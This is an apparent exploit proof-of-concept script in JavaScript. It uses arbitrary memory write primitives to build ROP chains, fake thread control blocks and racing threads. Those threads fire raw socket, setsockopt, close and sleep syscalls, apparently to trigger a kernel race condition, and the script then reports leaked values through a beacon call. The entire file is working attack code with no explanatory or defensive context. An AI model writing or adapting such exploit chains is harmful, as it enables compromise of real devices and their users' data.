globalThis.POC_ROUNDS = 1;
globalThis.POC_QUIET = true;
const IFX = 1, NTHR = 2, NSEC = 1000000000;
let dummy, fdslot, ts, params = [], stacks = [], tlss = [], marks = [];
function u64(a) {
  const o = a - native_context.stage.backing;
  return BigInt(stage_view.getUint32(o, true)) | (BigInt(stage_view.getUint32(o + 4, true)) << 32n);
}
function mkt(T, base, kind) {
  const st = malloc(0x1000), tl = malloc(0x1000), pr = malloc(0x68), mk = malloc(8);
  for (let i = 0; i < 0x1000; i++) { write8(st + i, 0); write8(tl + i, 0); }
  write64(tl + 0x10, tl + 0x200); // fake TCB: __error -> tcb+0x188 = tl+0x388
  for (let i = 0; i < 0x68; i++) write8(pr + i, 0);
  write64(mk, 0);
  const H = st + 0x800;
  const w = [];
  const q = (v) => w.push(v);
  if (kind === 0) {
    q(T.pop_rax); q(99); q(T.pop_rdi); q(IFX); q(T.pop_rsi); q(0x20000010);
    q(T.pop_rdx); q(dummy); q(T.pop_rcx); q(4); q(T.syscall_wrapper);
  } else {
    q(T.pop_rax); q(97); q(T.pop_rdi); q(2); q(T.pop_rsi); q(1); q(T.pop_rdx); q(0);
    q(T.syscall_wrapper); q(T.pop_rdi); q(fdslot); q(T.store_rax);
    q(T.pop_rax); q(99); q(T.pop_rdi); q(IFX); q(T.pop_rsi); q(0x20000003); q(T.pop_rdx); q(fdslot);
    q(T.pop_rcx); q(8); q(T.syscall_wrapper);
    q(T.pop_rax); q(99); q(T.pop_rdi); q(IFX); q(T.pop_rsi); q(0x20000007); q(T.pop_rdx); q(fdslot);
    q(T.pop_rcx); q(8); q(T.syscall_wrapper);
    q(T.pop_rax); q(6); q(T.pop_rdi); q(fdslot); q(native_context.module + 0x25b5a51); q(T.syscall_wrapper);
  }
  q(T.pop_rdi); q(mk); q(T.store_rax); q(T.pop_rsp); q(H);
  for (let i = 0; i < w.length; i++) write64(H + i * 8, w[i]);
  write64(pr, T.pop_rax);
  write64(pr + 0x10, st);
  write64(pr + 0x18, 0x800);
  write64(pr + 0x20, tl);
  write64(pr + 0x30, malloc(8));
  write64(pr + 0x38, malloc(8));
  params.push(pr); stacks.push(st); tlss.push(tl); marks.push(mk);
}
function poc_prepare() {
  const T = native_context.targets;
  const base = Number(T.errno_fn) - OFFSETS.lk_errno;
  dummy = malloc(8); fdslot = malloc(8); ts = malloc(0x10);
  for (let i = 0; i < 8; i++) { write8(dummy + i, 0); write8(fdslot + i, 0); }
  write64(ts, 0); write64(ts + 8, NSEC);
  params = []; stacks = []; tlss = []; marks = [];
  for (let i = 0; i < NTHR; i++) mkt(T, base, 0);
  mkt(T, base, 1);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const T = native_context.targets;
  const calls = [];
  for (const p of params) calls.push({ address: T.errno_fn - OFFSETS.lk_errno + 0x1d470, args: [p, 0x68], tag: 'thr' });
  calls.push({ rax: 240, address: T.syscall_wrapper, args: [ts, 0, 0, 0, 0, 0], tag: 'sleep' });
  return calls;
}
function poc_done() { return true; }
function poc_finish() {
  let s = '';
  for (let i = 0; i < marks.length; i++) s += `|m${i}=0x${u64(marks[i]).toString(16)}`;
  beacon('P229', `n=${params.length}|fd=0x${u64(fdslot).toString(16)}${s}`);
}
